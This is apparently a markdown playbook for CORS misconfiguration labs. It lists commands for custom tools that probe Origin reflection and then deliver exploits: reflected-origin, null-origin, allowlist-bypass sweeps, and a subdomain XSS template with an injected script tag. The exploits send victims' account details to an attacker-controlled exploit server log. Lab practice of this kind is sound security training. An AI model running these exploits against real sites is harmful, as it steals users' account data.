# CORS

Log in, probe the credentialed endpoint with a spoofed `Origin:` (`--session` is your own cookie), and branch on ACAO:

```
python -m lib.cors.probe <lab-url> --session <session-cookie> --path /accountDetails --origin https://example.com   # or --origin null
```

- arbitrary origin reflected → (1) reflect
- only `null` reflected      → (2) null
- neither reflected          → (3) bypass

## (1) reflect

```
python -m lib.cors.reflect <lab-url> <exploit-url> --path /accountDetails --sink /log   # --no-deliver to store only
```

## (2) null

```
python -m lib.cors.null <lab-url> <exploit-url> --path /accountDetails --sink /log   # --no-deliver to store only
```

## (3) bypass — sweep the origin-validation cheat sheet

```
python -m lib.cors.bypass <lab-url> --session <session-cookie> --path /accountDetails --trusted <whitelisted-host> --attacker <exploit-host> --list origins
```

## special — http subdomain in the allowlist (subdomain XSS)

```
python -m lib.cors.subdomain <lab-url> <exploit-url> --path /accountDetails --sink /log --template 'http://stock.{host}/?productId=4<script>{js}%3c/script>&storeId=1'   # --no-deliver to store only
```
